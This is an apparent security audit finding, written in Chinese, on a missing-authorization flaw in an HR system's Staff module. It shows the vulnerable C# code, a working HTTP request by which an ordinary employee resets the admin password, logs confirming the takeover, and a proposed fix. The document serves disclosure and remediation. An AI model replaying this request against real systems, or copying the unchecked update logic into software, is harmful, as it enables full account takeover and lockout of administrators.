# H-11 `Staff` 模块无角色检查 → 普通员工重置 admin 密码

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 8.8 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) |
| **漏洞类型** | CWE-862 缺失授权 / CWE-620 未验证的口令修改 |
| **前置条件** | 任意已登录账号（最低权限） |
| **影响** | 把**任意账号**（含 `admin`）的口令改成已知值，完全接管账号 |
| **位置** | `src_HRTL_Staff/HRTL_Staff/Staff.cs:406-472`（`Set_Update`），经 `Data.ashx` 的 `FormName=Staff&Command=Update` 到达 |
| **PCAP** | `pcap/H11-staff-admin-password-reset.pcapng`（3.1 KB） |
| **执行日志** | `pcap/H11-staff-admin-password-reset.log` |
| **重放脚本** | `probe_H11.sh` |
| **状态** | 已在本地实例复现（改密 → 登录成功 → 已恢复原口令） |

---

## 1. 为什么这条比 C-2 更严重

已有的 **C-2**（`LoginTo` 提权）是"临时借用 admin 身份"—— 攻击者拿到 admin 会话，但 admin 本人仍能正常登录，**改密即可踢掉攻击者**。

**H-11 是持久接管**：攻击者把 admin 的口令改成自己的，**真正的管理员从此登不进来**，攻击者独占控制权。这是两个完全不同的危害等级。

## 2. 漏洞代码

`Staff.cs` 整个类**没有任何角色判断**（`grep -c '"admin"' Staff.cs` = 0）：

```csharp
private async Task<string> Set_Update(string Data)
{
    List<Msg> list = new List<Msg>();
    Input input = sc.JsonToObj<Input>(Data);

    if (list.Count == 0)
    {
        string text = "UPDATE [HR_Staff] SET [UpdateTime]=datetime('now', 'localtime')";
        if (input.Data.Name != null)     text += ",[Name]='" + sc.DBstr(input.Data.Name) + "'";
        if (input.Data.Mobile != null)   text += ",[Mobile]='" + sc.DBstr(input.Data.Mobile) + "'";
        if (!string.IsNullOrEmpty(input.Data.PassWord))
            text += ",[PassWord]='" + sc.Md5Str(input.Data.PassWord.Trim()) + "'";   // ← 改密
        ...
        text = text + " WHERE " + Get_Where(input);      // ← WHERE 由请求体决定
```

`Get_Where`（`Staff.cs:600-640`）从请求体的 `Search.UserName` / `Search.ID` 生成条件：

```csharp
if (!string.IsNullOrEmpty(hr.Search.UserName))
    text = text + " AND [UserName]='" + sc.DBstr(hr.Search.UserName) + "' COLLATE NOCASE";
```

因此 `{"Search":{"UserName":"admin"},"Data":{"PassWord":"..."}}` 就能改 admin 的口令。

`Data.ashx` 的唯一门禁是"已登录"（`Data.cs:79`），`FormName` 由客户端自由指定。

## 3. 利用与证据

```http
POST /AJAX/Data.ashx
Cookie: userToken=emptok          # 普通员工 emp01
User-Agent: E/1.0
FormName=Staff&Command=Update
Data={"Search":{"UserName":"admin"},"Data":{"PassWord":"hacked123"}}
→ True
```

执行日志（完整闭环）：

```
-- Staff 类 admin 引用次数 (0 = 无任何角色校验) --
   0
-- 重置前 admin 口令哈希 --
    51A19D8A121CE581
-- 普通员工 emp01 提交 Staff/Update 修改 admin 口令 --
True
-- 重置后 admin 口令哈希 (已变为 md5(hacked123) 的截断) --
    7FAB1C26EB98CED9
    md5(hacked123) 截断 = 7FAB1C26EB98CED9
-- 用新口令登录 admin (账号完全被接管) --
Yes
```

四个证据点全部对上：哈希精确等于 `md5("hacked123")` 的中间 16 位、新口令登录返回 `Yes`、原管理员失去访问权。

## 4. 同一模块的其它破坏操作（均无角色检查）

| 命令 | 后果 |
|---|---|
| `Update`（含 `PassWord`） | **改任意账号口令 → 账号接管** |
| `Stop` | 停用任意账号，并把其名下客户改挂到指定人（`Staff.cs:520`） |
| `Start` | 启用任意账号 |
| `Delete` | 删除任意已停用账号 |
| `Insert` | 创建新员工账号（可自造高权限同名账号） |

已实测 `Stop`：普通员工停用了同事 `msg_b`，其客户被转移。

## 5. 危害

- **完全账号接管**：改 admin 口令后原管理员被锁在门外，属于最难察觉、最难恢复的攻击（需直接改库或走运维）；
- 可批量改密所有员工，或停用全部账号制造业务中断；
- 与 **C-5**（堆叠注入）、**C-1**（整库下载）叠加时，攻击者可长期潜伏并反复重置；
- 结合 **M-13**（审计日志可读）可先观察谁在查日志，规避检测。

## 6. 修复

**这是本次审计中优先级最高的一条修复项。**

```csharp
private async Task<string> Set_Update(string Data)
{
    string me = await sc.Get_UserName();
    Input input = sc.JsonToObj<Input>(Data);
    string target = input.Search?.UserName;

    bool isAdmin  = (me == "admin");
    bool isSelf   = string.Equals(me, target, StringComparison.OrdinalIgnoreCase);

    // 非管理员只能改自己，且不能改自己的账号状态
    if (!isAdmin && !isSelf) return "无权操作该账号";

    // 改密必须校验原口令（自助改密场景）
    if (!isAdmin && !string.IsNullOrEmpty(input.Data.PassWord))
    {
        if (!await VerifyOldPassword(me, input.OldPassWord)) return "原口令错误";
    }
    // 管理员改他人口令必须记审计（操作者/目标/时间/来源 IP）
    ...
}
```

要点：

1. **`Stop` / `Start` / `Delete` / `Insert` 全部必须是 admin-only**，不能只靠前端隐藏按钮；
2. 自助改密必须"验证原口令 + 强制失效该用户所有会话"；
3. 建议引入真正的角色体系（当前只有 `userName == "admin"` 这一条硬编码判断，没有任何角色表）；
4. 口令哈希也应升级（见总体报告 H-5：`md5` 中间 16 位、无盐、可彩虹表）。

## 7. 附：全部零角色检查的模块

对 22 个业务类逐一统计 `"admin"` 出现次数：

| 模块 | admin 引用 | 含义 |
|---|---|---|
| `Staff` | **0** | 账号管理全裸 |
| `System_Form` | **0** | 表单结构可改 |
| `System_Product` | **0** | 产品目录可删 |
| `System_Sale` | **0** | 销售配置可改 |
| `System_Search` | **0** | 搜索方案可改 |
| `System_Log` | **0** | 审计日志全公司可读 |
| `System_Cookie` | **0** | 偏好可跨用户读写 |
| `Data_IN_OUT` | **0** | 导入导出无门禁 |
| `Office_GPSSign` | **0** | 考勤 |
| `Office_Memorandum` | **0** | 备忘录 |
| `System_Message` | **0** | 站内信 |
| `Client*` / `Money` / `Note` | 1~2 | 仅读过滤用，写路径无授权 |

**11 个模块完全没有角色检查；其余模块的那 1~2 处也只是读过滤，不构成写授权。**
